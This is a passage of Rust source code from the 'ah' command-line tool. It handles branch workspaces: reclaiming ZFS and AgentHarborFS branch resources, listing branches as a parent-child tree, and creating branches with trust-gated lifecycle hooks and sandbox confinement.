    // handle now reports "was deleted" instead of pointing at a directory
    // that is not there, and the `--name` it held becomes reusable. Done
    // only after the reclaim succeeded — R2.
    tombstone_branch_workspace(db.pool(), branch_id).await;
    Ok(())
}

/// Retire the locator of a branch whose resources were confirmed reclaimed.
///
/// Best-effort and last: the reclaim is the obligation, and a locator that
/// outlives its working copy is a stale row, not a leak. Failing the delete over
/// it would leave the user with nothing to retry.
async fn tombstone_branch_workspace(pool: &sqlx::AnyPool, branch_id: &str) {
    let catalog = BranchWorkspaceStore::new(pool);
    if let Err(error) = catalog.mark_deleted(branch_id).await {
        tracing::warn!(
            target: "ah::branch",
            branch = %branch_id,
            error = %error,
            "reclaimed the branch but could not retire its recorded working copy"
        );
    }
}

/// Ask the snapshots daemon whether a terminated ZFS intent's exact closure
/// still exists; if it does, return the intent reopened to `terminating` so the
/// caller's confirmed cleanup reclaims it. `None` when it is confirmed gone.
async fn reopen_terminated_zfs_intent_if_present(
    store: &ResourceIntentStore,
    intent: &ResourceIntent,
) -> Result<Option<ResourceIntent>> {
    let Ok(cleanup_token) = durable_zfs_cleanup_token(intent) else {
        // A terminal row with no derivable closure names nothing to re-check.
        return Ok(None);
    };
    let branch = intent.branch_id.clone();
    let lease = intent.idempotency_token.clone();
    let present = tokio::task::spawn_blocking(move || {
        ah_fs_snapshots::ZfsProvider::new().workspace_present_exact(&cleanup_token, &branch, &lease)
    })
    .await
    .map_err(|error| anyhow::anyhow!("ZFS presence check worker failed: {error}"))?
    .with_context(|| {
        format!(
            "branch {}: could not confirm whether its terminated ZFS resource {} is gone",
            intent.branch_id,
            intent.resource_identity.as_deref().unwrap_or(&intent.planned_name)
        )
    })?;
    if !present {
        return Ok(None);
    }
    tracing::warn!(
        target: "ah::branch",
        branch = %intent.branch_id,
        intent = %intent.id,
        "ZFS resource intent was terminated but its closure is still present; reopening it for cleanup"
    );
    Ok(Some(store.reopen_terminated(&intent.id, true).await?))
}

async fn cleanup_durable_zfs_branch(
    branch_id: &str,
    store: &ResourceIntentStore,
) -> Result<Vec<CleanupExecution>> {
    let intents = store.list_for_branch(branch_id).await?;
    let mut executed = Vec::new();
    for intent in intents.into_iter().filter(|intent| intent.provider == LedgerProvider::Zfs) {
        let intent = match intent.state {
            ResourceIntentState::Creating
            | ResourceIntentState::Running
            | ResourceIntentState::Terminating => intent,
            // A terminal row is an earlier observation that the closure was
            // gone. Re-check it: a closure marked terminated while its datasets
            // still exist is otherwise unreclaimable by every path (observed
            // 2026-10-07, branch-bf3663be-…: "No resources found" while its
            // clone and snapshot remained).
            ResourceIntentState::Terminated => {
                match reopen_terminated_zfs_intent_if_present(store, &intent).await? {
                    Some(reopened) => reopened,
                    None => continue,
                }
            }
            ResourceIntentState::Failed => continue,
        };
        // Name the resource this failed on. Without it a branch whose durable
        // plan cannot yield a cleanup token fails with a bare parse complaint
        // and the operator has no way to tell which of the branch's resources
        // is unreclaimable.
        let cleanup_token = durable_zfs_cleanup_token(&intent).with_context(|| {
            format!(
                "branch {branch_id}: no cleanup token can be derived for its ZFS resource {} \
                 (intent {}, state {}) — the branch cannot be reclaimed until that is resolved",
                intent.resource_identity.as_deref().unwrap_or(&intent.planned_name),
                intent.id,
                intent.state.as_db_str(),
            )
        })?;
        let targets =
            ah_fs_snapshots::zfs_cleanup_targets(&cleanup_token).map_err(anyhow::Error::from)?;
        WorkspaceCleanupArgs {
            cleanup_token,
            exec_path: PathBuf::from("."),
        }
        .run(None)
        .await
        .with_context(|| format!("Failed to clean durable ZFS branch {branch_id}"))?;
        executed.extend(targets.into_iter().map(|identity| CleanupExecution {
            provider: ResourceProviderKind::Zfs,
            identity,
            outcome: DestroyOutcome::Destroyed,
        }));
    }
    Ok(executed)
}

/// Discharge the AgentHarborFS obligations of `branch_id`: each live
/// `agentharborfs-branch` ledger row whose identity is the branch's cleanup
/// token is torn down through that token (which deletes the AgentHarborFS
/// branch over its mount's control file, `snapshot.md` § `delete`) and then
/// closed.
///
/// The shared closure reaper cannot do this: it inventories AgentHarborFS
/// branches only through a control transport injected for one mount
/// ([`ah_fs_snapshots::resource_provider::local_resource_providers_with_branch_control`]),
/// while a branch made by `ah branch create` lives on the on-demand mount of
/// its own workspace. Without this, `ah branch delete` of such a branch
/// reported "No resources found", deleted nothing and left the row
/// `running`, so the branch stayed listed and its children never showed
/// their parent as deleted.
///
/// An interpose branch (`interpose`: its recorded daemon endpoint and daemon
/// branch id) is deleted through `branch.delete` on that endpoint **without
/// force**: while a live process is bound to it the daemon refuses
/// (`EBUSY`), the obligation stays open and the branch stays enterable, and
/// `ah branch delete` exits 1 naming it (`specs/CLI/snapshot.md`
/// § `delete`). Its daemon session goes with the branch; the daemon itself
/// is long-lived and keeps serving every other branch.
async fn cleanup_agentharborfs_ledger_branch(
    branch_id: &str,
    store: &ResourceIntentStore,
    interpose: Option<(PathBuf, String)>,
) -> Result<Vec<CleanupExecution>> {
    let mut executed = Vec::new();
    for intent in store.list_for_branch(branch_id).await? {
        if intent.provider != LedgerProvider::AgentHarborFsBranch
            || !matches!(
                intent.state,
                ResourceIntentState::Running | ResourceIntentState::Terminating
            )
        {
            continue;
        }
        let Some(token) = intent
            .resource_identity
            .clone()
            .filter(|identity| identity.starts_with("agentharborfs:"))
        else {
            continue;
        };
        if let (Some((endpoint, daemon_branch)), true) =
            (&interpose, token.starts_with("agentharborfs:interpose:"))
        {
            // Asked before the row is marked terminating: a refusal (a live
            // process is bound) must leave the branch usable, and a delete
            // the daemon already performed is found gone on the next try.
            delete_interpose_branch_at(branch_id, endpoint, daemon_branch).await?;
            if intent.state == ResourceIntentState::Running {
                store.mark_terminating(&intent.id).await?;
            }
            store.mark_terminated(&intent.id, true).await?;
            executed.push(CleanupExecution {
                provider: ResourceProviderKind::AgentHarborFsBranch,
                identity: token,
                outcome: DestroyOutcome::Destroyed,
            });
            continue;
        }
        if intent.state == ResourceIntentState::Running {
            store.mark_terminating(&intent.id).await?;
        }
        WorkspaceCleanupArgs {
            cleanup_token: token.clone(),
            exec_path: PathBuf::from("."),
        }
        .run(None)
        .await
        .with_context(|| format!("Failed to delete the AgentHarborFS branch of {branch_id}"))?;
        // The teardown deletes the branch over the control file and fails
        // unless the daemon answered; its success is the observation that it
        // is gone.
        store.mark_terminated(&intent.id, true).await?;
        executed.push(CleanupExecution {
            provider: ResourceProviderKind::AgentHarborFsBranch,
            identity: token,
            outcome: DestroyOutcome::Destroyed,
        });
    }
    Ok(executed)
}

/// Why `ah branch create` refuses to make an AgentHarborFS interpose branch
/// on this platform, or `None` when it may.
///
/// On Windows an interpose branch needs a long-lived per-user interpose
/// daemon that the shim's hooks redirect to (A6: "Windows interpose does not
/// involve WinFSP"). Until WA3d provides one, naming the transport fails
/// closed: the old path mounted a WinFsp volume as a safety net, or served a
/// branch that went with its creator (`specs/Workspace-Repositories.md`
/// § "Preparing a session subset", step 2, the Windows interpose paragraph;
/// `specs/AgentHarborFS/AgentHarborFS.md` § Interpose). `auto` and the
/// kernel transports are unaffected. `windows` is the target platform, a
/// parameter so the rule is tested on every host.
pub(crate) fn windows_interpose_refusal(
    fs_snapshots: Option<FsSnapshotsType>,
    windows: bool,
) -> Option<&'static str> {
    (windows && fs_snapshots == Some(FsSnapshotsType::AgentHarborFsInterpose))
        .then_some(ah_core::branch_ops::WINDOWS_INTERPOSE_UNAVAILABLE)
}

/// The provider `ah branch create --for-launch` makes the working copy of
/// `source_dir` with, or the launch's refusal
/// ([`crate::launch_copy::provider_for_launch`]).
async fn launch_provider(
    asked: FsSnapshotsType,
    working_copy: WorkingCopyMode,
    from_snapshot: Option<&str>,
    source_dir: &Path,
) -> Result<crate::launch_copy::LaunchProvider> {
    use crate::launch_copy::{LaunchCopy, Start, configured_provider, provider_for_launch};
    let snapshot = match from_snapshot {
        Some(selector) => {
            crate::agent::workspace::resolve_starting_point_record(selector, source_dir)
                .await?
                .as_ref()
                .map(crate::agent::workspace::snapshot_ref_from_record)
                .transpose()?
        }
        None => None,
    };
    let start = match &snapshot {
        None => Start::Folder,
        Some(snapshot) if ah_fs_snapshots::is_interpose_snapshot(snapshot) => {
            Start::InterposeSnapshot(snapshot.label.as_deref().unwrap_or(&snapshot.id))
        }
        Some(_) => Start::Snapshot,
    };
    provider_for_launch(
        &LaunchCopy {
            asked,
            configured: configured_provider(),
            working_copy,
            start,
        },
        std::env::consts::OS,
        || crate::agent::workspace::detect_best_cow_provider(source_dir),
        ah_fs_snapshots::fskit_unavailable_reason,
    )
}

/// `branch.delete` (no force) of the interpose branch `daemon_branch` that
/// serves `branch_id`, on the daemon at `endpoint`.
async fn delete_interpose_branch_at(
    branch_id: &str,
    endpoint: &Path,
    daemon_branch: &str,
) -> Result<()> {
    #[cfg(any(target_os = "linux", target_os = "macos"))]
    {
        let endpoint = endpoint.to_path_buf();
        let daemon_branch = daemon_branch.to_string();
        let shown = endpoint.display().to_string();
        tokio::task::spawn_blocking(move || {
            ah_fs_snapshots::delete_interpose_branch(&endpoint, &daemon_branch)?;
            // The session's last branch ends it, and the supervisor reclaims
            // its runtime directory; a session still holding a child branch
            // or a snapshot keeps running.
            ah_fs_snapshots::release_interpose_session_if_empty(&endpoint)
        })
        .await
        .map_err(|error| anyhow::anyhow!("interpose branch delete worker failed: {error}"))?
        .with_context(|| {
            format!(
                "branch {branch_id}: the AgentHarborFS daemon at {shown} did not delete its \
                 interpose branch"
            )
        })?;
        Ok(())
    }
    #[cfg(not(any(target_os = "linux", target_os = "macos")))]
    {
        let _ = (endpoint, daemon_branch);
        bail!(
            "branch {branch_id} is an AgentHarborFS interpose branch, which this platform does not serve"
        )
    }
}

impl RestBranchListArgs {
    async fn run(self, config: &Config, json: bool) -> Result<()> {
        if targets_local_ledger(&self.rest, config) {
            return self.run_local(json).await;
        }
        self.run_remote(config, json).await
    }

    /// REST path: `GET /api/v1/branches`. Unchanged from the pre-fix behaviour.
    async fn run_remote(self, config: &Config, json: bool) -> Result<()> {
        let target = self.rest.client(config)?;
        let response = target
            .rest_client()
            .list_agentharborfs_branches(Some(&ListAgentHarborFsBranchesQuery {
                workspace_path: self.workspace_path,
                session_id: self.session_id,
            }))
            .await?;
        if json {
            print_json(&response)
        } else {
            for branch in response.branches {
                write_stdout_line(format!("{}\t{}", branch.id, branch.workspace_path))?;
            }
            Ok(())
        }
    }

    /// Local path: the branches the local resource-intent ledger owns.
    ///
    /// This is the listing `specs/Task-Resource-Management.md` §6 assigns to
    /// `ah branch list` — "shows age/last-activity and flags abandoned
    /// branches" — which is exactly what `ah branch resources` prints, from the
    /// same rows and through the same helpers. `list` adds one line per resource
    /// the branch still owns, because that is what makes the printed id
    /// actionable: it is the id `ah branch delete` / `ah branch rm` take, and the
    /// resource line is where a stranded clone becomes visible.
    async fn run_local(self, json: bool) -> Result<()> {
        if self.workspace_path.is_some() {
            bail!(
                "--workspace-path filters a server's branch index; the local \
                 resource-intent ledger records branches by id. Drop the flag to list \
                 this host's branches, or pass --remote-server to query a server"
            );
        }
        if self.session_id.is_some() {
            bail!(
                "--session filters a server's branch index; the local resource-intent \
                 ledger records branches by id. Drop the flag to list this host's \
                 branches, or pass --remote-server to query a server"
            );
        }

        let db = crate::agent::branch::open_branch_intent_db().await?;
        let store = ResourceIntentStore::new(db.pool());
        let catalog = BranchWorkspaceStore::new(db.pool());
        let listings = ledger_branch_listings(&store, DEFAULT_ABANDONED_AFTER_DAYS).await?;
        // The locator for each branch, so the listing can print the handle and
        // the working copy `ah branch exec` / `enter` will use. Without it a user
        // is shown ids and told to enter branches by name.
        let recorded = catalog.list_live().await.context("Failed to list this host's branches")?;

        let mut rows = Vec::with_capacity(listings.len());
        for listing in listings {
            let resources = ledger_branch_resources(&store, &listing.branch_id).await?;
            let workspace = recorded.iter().find(|row| row.branch_id == listing.branch_id).cloned();
            rows.push((listing, resources, workspace));
        }
        // Branches whose provider records no ledger obligation (git worktrees,
        // Btrfs subvolumes, in-place) exist only in the catalog. They were
        // invisible to `list` before, which is exactly how a user ends up unable
        // to name the branch they just created.
        let catalog_only: Vec<&BranchWorkspace> = recorded
            .iter()
            .filter(|row| !rows.iter().any(|(listing, _, _)| listing.branch_id == row.branch_id))
            .collect();

        // The tree of genesis (WA3b D1): each branch's recorded parent, from
        // the catalog or, for a branch it does not hold, the ledger.
        let mut entries = Vec::with_capacity(rows.len() + catalog_only.len());
        for (listing, resources, workspace) in &rows {
            let parent = recorded_parent(&store, workspace.as_ref(), &listing.branch_id).await;
            let mut lines = vec![branch_listing_line(listing)];
            lines.extend(workspace.iter().map(workspace_line));
            lines.extend(resources.iter().map(intent_line));
            entries.push(TreeEntry {
                branch_id: listing.branch_id.clone(),
                parent,
                created_by_session: workspace.as_ref().and_then(|w| w.created_by_session.clone()),
                lines,
                json: branch_with_resources_json(listing, resources, workspace.as_ref()),
            });
        }
        for row in &catalog_only {
            entries.push(TreeEntry {
                branch_id: row.branch_id.clone(),
                parent: row.parent_branch_id.clone(),
                created_by_session: row.created_by_session.clone(),
                lines: vec![
                    format!("  {} — no owned resources", row.branch_id),
                    workspace_line(row),
                ],
                json: catalog_only_branch_json(row),
            });
        }
        let live: std::collections::HashSet<String> =
            entries.iter().map(|e| e.branch_id.clone()).collect();
        // Inside a branch, `list` shows that branch's subtree.
        let enclosing = enclosing_branch_id();
        let ordered = order_branch_tree(entries, enclosing.as_deref());

        if json {
            let branches: Vec<_> = ordered
                .into_iter()
                .map(|(_, mut entry)| {
                    let deleted = entry.parent.as_ref().is_some_and(|p| !live.contains(p));
                    if let Some(object) = entry.json.as_object_mut() {
                        object.insert("parent_branch_id".into(), json!(entry.parent));
                        object.insert("parent_deleted".into(), json!(deleted));
                        object.insert("created_by_session".into(), json!(entry.created_by_session));
                    }
                    entry.json
                })
                .collect();
            print_json(&json!({ "branches": branches, "count": branches.len() }))
        } else if ordered.is_empty() {
            write_stdout_line(NO_LEDGER_BRANCHES)
        } else {
            write_stdout_line(LEDGER_BRANCHES_HEADER)?;
            for (depth, entry) in ordered {
                let indent = "  ".repeat(depth);
                for (index, line) in entry.lines.iter().enumerate() {
                    let mut line = format!("{indent}{line}");
                    if index == 0 {
                        // An orphan: a root whose recorded parent is gone. It
                        // is an obligation like any branch, closed by whoever
                        // decides it is stale (HC1).
                        if let Some(parent) = entry.parent.as_ref().filter(|p| !live.contains(*p)) {
                            line.push_str(&format!(" — parent {parent} (deleted)"));
                        }
                        if let Some(session) = &entry.created_by_session {
                            line.push_str(&format!(" — created by session {session}"));
                        }
                    }
                    write_stdout_line(line)?;
                }
            }
            Ok(())
        }
    }
}

impl RestBranchCreateArgs {
    async fn run(self, config_result: &ConfigResult, json: bool) -> Result<()> {
        // Agentic-UX M9: an `--executor` target is resolved and gated FIRST,
        // ahead of every branch of the routing below, so a request that
        // cannot be served costs the caller nothing at all. This is the
        // earliest point in the command, deliberately: the local path's own
        // "check the name before the pre-create hook" ordering exists for the
        // same reason, and a capability mismatch is cheaper to detect than a
        // name collision.
        if self.branch_id.is_some()
            && (self.executor.is_some() || self.rest.remote_server.is_some())
        {
            bail!(
                "--branch-id names the branch of a local workspace; it cannot be combined with \
                 --executor or --remote-server"
            );
        }
        if let Some(executor_id) = self.executor.clone() {
            crate::executor::discovery::resolve_executor_target(
                &self.rest,
                &config_result.config,
                &executor_id,
                &ah_executor_features::manifest::RequestedCapabilities {
                    working_copy: self.working_copy,
                    operating_system: None,
                    sandbox_profile: None,
                },
            )
            .await?;
            return self.run_remote(&config_result.config, json).await;
        }
        // Route to the REST AgentHarborFS branch-from-snapshot endpoint only when an
        // explicit `--remote-server` target is given (per CLI.md: "when
        // --remote-server is given, against a server's /api/v1/branches
        // endpoints"). Otherwise this is the provider-agnostic local
        // provisioning primitive that supersedes `ah agent workspace prepare`.
        if self.rest.remote_server.is_some() {
            return self.run_remote(&config_result.config, json).await;
        }
        self.run_local(config_result, json).await
    }

    /// REST path: `POST /api/v1/branches` (create a task-management AgentHarborFS
    /// branch from a snapshot). Preserves the pre-M17 behavior.
    async fn run_remote(self, config: &Config, json: bool) -> Result<()> {
        let from_snapshot = self.from_snapshot.clone().ok_or_else(|| {
            anyhow::anyhow!("--from-snapshot is required when creating a branch on a remote server")
        })?;
        let executor_id = self.executor.clone();
        let target = if executor_id.is_some() {
            // An `--executor` target names a machine, not a server, so the
            // REST endpoint is resolved the way every other discovery-backed
            // command resolves it — an explicit target if there is one, the
            // local resident daemon otherwise. `self.rest.client` would have
            // demanded `--remote-server` and made `--executor` unusable
            // without it.
            self.rest.client_or_observe_local_daemon(config).await?
        } else {
            self.rest.client(config)?
        };
        let response = target
            .rest_client()
            .create_agentharborfs_branch_on(
                &CreateAgentHarborFsBranchRequest {
                    from_snapshot,
                    name: self.name,
                    session_id: self.session_id,
                },
                executor_id.as_deref(),
            )
            .await?;
        if json {
            // The executor the branch was created for is a fact a `--json`
            // caller cannot otherwise recover, and it is the coordinate the
            // following `ah session new --executor` needs.
            let mut value =
                serde_json::to_value(&response).context("failed to serialize the branch")?;
            if let (Some(object), Some(executor_id)) = (value.as_object_mut(), executor_id) {
                object.insert("executor_id".to_string(), json!(executor_id));
            }
            print_json(&value)
        } else {
            write_stdout_line(response.id)
        }
    }

    /// Local, provider-agnostic path (M17): run the `[branch] pre-create` hook,
    /// provision the workspace via the same core the removed `ah agent workspace
    /// prepare` used, record the durable resource obligation, run `post-create`
    /// inside the branch, and emit the JSON/human contract (+ `branch_id`).
    async fn run_local(self, config_result: &ConfigResult, json: bool) -> Result<()> {
        let config = &config_result.config;
        let source_dir = match &self.cwd {
            Some(cwd) => cwd.clone(),
            None => std::env::current_dir().context("Failed to get current directory")?,
        };

        let source_dir = dunce::canonicalize(&source_dir)
            .with_context(|| format!("resolve branch source {}", source_dir.display()))?;

        #[cfg(target_os = "linux")]
        if self.for_sandbox && self.working_copy != Some(WorkingCopyMode::InPlace) {
            let root = ah_core::repository_isolation::workspace_root(&source_dir);
            crate::credentials::sandbox_hiding::launch_places::refuse_copy(
                root.as_deref().unwrap_or(&source_dir),
            )?;
        }

        // Refused before any hook runs, any id is reserved or anything is
        // allocated (WA3b A6, until WA3d).
        if let Some(refusal) = windows_interpose_refusal(self.fs_snapshots, cfg!(windows)) {
            bail!("{refusal}");
        }

        let working_copy = self.working_copy.unwrap_or(WorkingCopyMode::Isolated);
        let mut fs_snapshots = self.fs_snapshots.unwrap_or(FsSnapshotsType::Auto);
        if self.for_launch {
            let launch = launch_provider(
                fs_snapshots,
                working_copy,
                self.from_snapshot.as_deref(),
                &source_dir,
            )
            .await?;
            if let Some(notice) = launch.notice {
                writeln!(
                    io::stderr(),
                    "{}{notice}",
                    ah_core::branch_ops::LAUNCH_NOTICE_PREFIX
                )?;
            }
            fs_snapshots = launch.provider;
        }

        // Resolve the two lifecycle hooks with trust-tiering. Flag/env overrides
        // are explicit at invocation and therefore trusted; config-file hooks are
        // gated on their introducing scope. A string's interpreter comes from the
        // SAME merged configuration the hooks themselves came from, chosen for
        // the layer of the hook; a missing one surfaces at spawn time with
        // `BuildShell::hint()` attached.
        let shell_for = |tier| hook_shell_for(config_result, tier);
        let mut skipped_hooks = Vec::new();
        let sandboxed_session = self.for_sandbox || session_sandbox_active();
        let pre_hook = resolve_branch_hook(
            HookKind::PreCreate,
            self.branch_pre_create.as_deref(),
            config.branch(),
            &config_result.provenance,
            ConsentFolders::of(config_result),
            &shell_for,
            sandboxed_session.then_some(&mut skipped_hooks),
        )
        .await?;
        let post_hook = resolve_branch_hook(
            HookKind::PostCreate,
            self.branch_post_create.as_deref(),
            config.branch(),
            &config_result.provenance,
            ConsentFolders::of(config_result),
            &shell_for,
            sandboxed_session.then_some(&mut skipped_hooks),
        )
        .await?;

        for skipped in &skipped_hooks {
            let _ = writeln!(io::stderr(), "warning: {skipped}");
        }

        // Mint the provider-agnostic ownership-root id up front so it is
        // available to both hooks and the JSON contract.
        let branch_id = branch_id_for_create(self.branch_id.as_deref())?;
        if self.branch_id.is_some() {
            // Nothing is allocated, and no hook runs, under an id nothing
            // reserved: the flag is for the allocator a supervised launch hands
            // the id its obligation already names, never a way to pick (or
            // collide with) another session's branch.
            let (pool, ledger) = open_reservation_ledger().await?;
            ensure_open_obligation_names_branch(&pool, &branch_id)
                .await
                .map_err(|error| anyhow::anyhow!("{error} (ledger consulted: {ledger})"))?;
        }

        // Check the name BEFORE the pre-create hook, so a name that cannot work
        // costs nothing: no hook side effects, no allocation, no obligation.
        // The availability check is advisory — the partial unique index is what
        // actually makes the name unique — but it turns the common case
        // (re-running a create) into a clear message instead of a failure after
        // the workspace already exists.
        if let Some(name) = self.name.as_deref() {
            validate_branch_name(name)?;
            ensure_branch_name_available(name).await?;
        }

        // Decide the effective provider BEFORE allocating, so an AgentHarborFS branch
        // can record its obligation through the M13/M16 ledger path with genuine
        // record-before-allocate ordering.
        let uses_agentharborfs = create_uses_agentharborfs(fs_snapshots, working_copy, &source_dir);
        let session_owned = std::env::var_os("AH_BRANCH_EPHEMERAL_OWNER").is_some();
        // The branch's genesis parent (`specs/CLI/snapshot.md` § `ah branch
        // create`, "Parent"): the confirmed enclosing branch when it branches
        // that branch's current state; for a `--from-snapshot` branch, the
        // branch the snapshot was taken of (recorded with a local snapshot,
        // `ah snapshot create`), or none for one taken of a plain directory.
        let parent_branch_id = match self.from_snapshot.as_deref() {
            None => enclosing_branch_id(),
            Some(selector) => {
                crate::agent::workspace::resolve_starting_point_record(selector, &source_dir)
                    .await?
                    .as_ref()
                    .and_then(crate::snapshot_cmd::local::source_branch)
            }
        };
        let created_by_session = creating_session_id();
        // What the provider snapshots. A branch made inside branch `B` holds
        // `B`'s current state ("Parent"), but inside a branch bound over its
        // source the source path is `B` only in this process's mount
        // namespace: the Btrfs daemon, outside it, and AgentHarborFS, whose
        // branches are directories of one mount, would capture the source
        // `B` was made from. So they are given `B`'s provider path. The
        // branch is still recorded at the visible `source_dir`, where
        // `exec`/`enter` bind it.
        let snapshot_source = parent_branch_id
            .as_ref()
            .and_then(|_| crate::branch_context::enclosing_provider_path(&source_dir))
            .unwrap_or_else(|| source_dir.clone());

        let prepare_args = WorkspacePrepareArgs {
            working_copy,
            fs_snapshots,
            cwd: Some(snapshot_source),
            from_snapshot: self.from_snapshot.clone(),
            json: false,
            task_id: self.task_id.clone(),
            base_branch: self.base_branch.clone(),
        };

        // --- pre-create hook (host, source workspace, BEFORE allocation) ---
        // The obligation is recorded only after pre-create succeeds, so a failing
        // pre-hook aborts with nothing allocated (R1).
        if let Some(resolved) = &pre_hook {
            let ctx = BranchContext::before_allocation(&branch_id, self.task_id.as_deref());
            run_branch_hook(
                "pre-create",
                &resolved.hook,
                &source_dir,
                &ctx,
                &resolved.shell,
            )
            .context("branch pre-create hook failed; nothing allocated")?;
        }

        // Freeze the boundary after pre-create can establish workspace markers,
        // and before allocation or post-create can change the source again.
        let workspace_root = ah_core::repository_isolation::workspace_root(&source_dir)
            .with_context(|| format!("resolve workspace root for {}", source_dir.display()))?;

        // --- allocation ---
        //
        // A provider that records a ledger obligation commits the branch's
        // genesis parent with it, before allocating (`specs/CLI/snapshot.md`
        // § `ah branch create`, "Parent"); see `genesis_store`.
        let (mut output, owns_zfs_workspace) = if uses_agentharborfs {
            (
                provision_agentharborfs_branch_with_obligation(
                    &branch_id,
                    parent_branch_id.as_deref(),
                    prepare_args,
                )
                .await?,
                false,
            )
        } else {
            let db = crate::agent::branch::open_branch_intent_db().await?;
            let store = genesis_store(db.pool(), &branch_id, parent_branch_id.as_deref());
            let prepared = if session_owned {
                prepare_args.prepare_with_zfs_intent(&branch_id, &store).await
            } else {
                prepare_args.prepare_with_persistent_zfs_intent(&branch_id, &store).await
            }
            .context("Failed to prepare branch workspace")?;
            let owns_zfs = prepared.zfs_intent.is_some();
            (prepared.output, owns_zfs)
        };
        output.branch_id = Some(branch_id.clone());
        output.skipped_hooks = skipped_hooks;
        // `launch_provider` refuses every known way to an interpose branch
        // before one is made; a branch that is one all the same goes again.
        if self.for_launch && output.interpose.is_some() {
            let cleanup = cleanup_created_branch(&output).await;
            return Err(branch_creation_failure_with_cleanup(
                crate::launch_copy::refusal(
                    "the provider made an interpose branch",
                    crate::launch_copy::Instead::Provider,
                ),
                cleanup,
                "the branch made for the launch was removed",
                "the branch made for the launch could not be removed; its cleanup remains \
                 retryable",
            ));
        }
        // An interpose branch is entered by binding to it, at the source path
        // (`specs/CLI/snapshot.md` § `ah branch exec`, "Branches isolated by
        // process interposition"): the post-create hook and `--exec` run
        // bound, as `ah branch exec` does.
        let interposed =
            output.interpose.as_ref().map(|binding| crate::branch_context::InterposeView {
                source_path: source_dir.clone(),
                upper_path: output.exec_path.clone(),
                endpoint: binding.endpoint.clone(),
                daemon_branch_id: binding.branch_id.clone(),
            });

        if owns_zfs_workspace
            && session_owned
            && std::env::var_os("AH_BRANCH_DISABLE_AUTO_HEARTBEAT").is_none()
        {
            if let Err(error) = spawn_branch_owner_heartbeat(&branch_id, &output).await {
                let cleanup = cleanup_created_branch(&output).await;
                return Err(branch_creation_failure_with_cleanup(
                    error,
                    cleanup,
                    "branch heartbeat handoff failed; branch cleaned up",
                    "branch heartbeat handoff failed and cleanup remains retryable",
                ));
            }
        }

        // --- post-create hook (INSIDE the new branch, AFTER allocation) ---
        if let Some(resolved) = &post_hook {
            let mut ctx = BranchContext::at_provider_path(
                &branch_id,
                &output.exec_path,
                &output.provider,
                output.task_branch.as_deref().or(self.task_id.as_deref()),
            );
            if let Some(view) = &interposed {
                ctx.branch_path = Some(&view.source_path);
            }
            // An untrusted (repo/repo-user) post-create of a sandboxed session
            // got here only if this process is in an agent's sandbox already
            // (Configuration.md §"[branch] Section").
            let confine = resolved.untrusted && session_sandbox_active();
            let result = if confine {
                run_branch_hook_confined(
                    "post-create",
                    &resolved.hook,
                    &output.exec_path,
                    &ctx,
                    &resolved.shell,
                )
            } else {
                match &interposed {
                    Some(view) => run_branch_hook_bound(
                        "post-create",
                        &resolved.hook,
                        view,
                        &ctx,
                        &resolved.shell,
                    ),
                    None => run_branch_hook(
                        "post-create",
                        &resolved.hook,
                        &output.exec_path,
                        &ctx,
                        &resolved.shell,
                    ),
                }
            };
            if let Err(err) = result {
                // A failed bootstrap must not leave a half-prepared branch behind:
                // discharge the obligation by tearing the branch down.
                let cleanup = cleanup_created_branch(&output).await;
                return Err(branch_creation_failure_with_cleanup(
                    err,
                    cleanup,
                    "branch post-create hook failed; branch cleaned up",
                    "branch post-create hook failed and cleanup remains retryable",
                ));
            }
        }

        // --- record where the working copy is (the locator `exec`/`enter` resolve) ---
        //
        // Only for a branch the caller will keep: every internal launcher marks
        // its workspace session-owned and tears it down itself, so recording
        // those would fill the catalog with rows for directories that are about
        // to disappear.
        if !session_owned {
            if let Err(error) = record_branch_workspace(
                &branch_id,
                self.name.as_deref(),
                &source_dir,
                &workspace_root,
                &output,
                BranchGenesis {
                    parent_branch_id: parent_branch_id.as_deref(),
                    created_by_session: created_by_session.as_deref(),
                },
            )
            .await
            {
                // Same shape as a failed post-create: the branch exists, the
                // user cannot address it, so discharge the obligation instead of
                // leaving a workspace nothing records.
                let cleanup = cleanup_created_branch(&output).await;
                return Err(branch_creation_failure_with_cleanup(
                    error,
                    cleanup,
                    "could not record the branch's working copy; branch cleaned up",
                    "could not record the branch's working copy and cleanup remains retryable",
                ));
            }
        }

        // --- run inside, or report ---
        if !self.exec.is_empty() {
            let argv: Vec<std::ffi::OsString> =
                self.exec.iter().map(std::ffi::OsString::from).collect();
            let view = match interposed {
                Some(view) => crate::branch_context::BranchView::Interposed(view),
                None => crate::branch_context::plan_recorded_workspace_branch_view(
                    &output.exec_path,
                    &source_dir,
                    &output.provider,
                    Some(&workspace_root),
                )?,
            };
            let ctx = BranchContext {
                branch_id: &branch_id,
                branch_path: Some(view.visible_path()),
                provider_exec_path: Some(view.provider_path()),
                provider: &output.provider,
                task_id: output.task_branch.as_deref().or(self.task_id.as_deref()),
            };
            return launch_in_branch(ctx, &view, &output.exec_path, &argv).await;
        }

        emit_branch_create_output(&output, json, self.name.as_deref())
    }
}

async fn spawn_branch_owner_heartbeat(
    branch_id: &str,
    workspace: &WorkspacePrepareOutput,
) -> Result<()> {
    let parent = ah_proc_contain::identity::parent_pid(std::process::id())
        .ok_or_else(|| anyhow::anyhow!("cannot identify branch owner process"))?;
    let cleanup_token = workspace
        .cleanup_token
        .as_deref()
        .filter(|token| !token.is_empty())
        .ok_or_else(|| anyhow::anyhow!("ZFS branch owner heartbeat requires a cleanup token"))?;
    crate::agent::workspace::spawn_workspace_owner_heartbeat(
        branch_id,
        parent,
        Some((cleanup_token, &workspace.exec_path)),
    )
    .await
    .context("failed to start branch owner heartbeat")?;
    Ok(())
}

/// Which lifecycle hook is being resolved (for error/audit messages).
#[derive(Clone, Copy)]
enum HookKind {
    PreCreate,
    PostCreate,
}

impl HookKind {
    fn provenance_key(self) -> &'static str {
        match self {
            HookKind::PreCreate => "branch.pre-create",
            HookKind::PostCreate => "branch.post-create",
        }
    }
    fn label(self) -> &'static str {
        match self {
            HookKind::PreCreate => "pre-create",
            HookKind::PostCreate => "post-create",
        }
    }
}

/// A resolved `[branch]` hook plus the trust context needed to decide whether
/// its `post-create` must be sandbox-confined.
struct ResolvedHook {
    hook: CommandHook,
    /// True when the hook was introduced by an untrusted (`repo`/`repo-user`)
    /// config scope and therefore consent-gated + confined.
    untrusted: bool,
    /// The interpreter of the hook's string form.
    shell: BuildShell,
}

/// The stable scope tag used for consent-record keys and audit output (matches
/// the `format_scope` strings the config commands print).
fn scope_db_tag(scope: Scope) -> &'static str {
    match scope {
        Scope::BuiltIn => "built-in",
        Scope::System => "system",
        Scope::Managed => "managed",
        Scope::DbOrg => "db-org",
